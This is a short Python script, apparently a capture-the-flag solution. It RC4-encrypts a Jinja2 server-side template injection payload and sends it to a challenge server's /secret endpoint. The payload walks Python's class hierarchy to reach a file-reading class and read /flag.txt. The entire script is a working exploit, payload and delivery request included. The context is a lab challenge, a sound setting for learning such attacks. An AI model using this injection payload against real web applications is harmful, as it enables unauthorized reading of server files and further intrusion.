from pwn import *
from Crypto.Cipher import ARC4
import requests
key = b'HereIsTreasure'
msg = b"{{''.__class__.__mro__.__getitem__(2).__subclasses__().pop(40)('/flag.txt').read()}}"

enc = ARC4.new(key).encrypt(msg)

enc = ''.join(map(chr, enc)).encode()

req = requests.get('http://node5.anna.nssctf.cn:29978/secret', {'secret': enc})
print(req.text)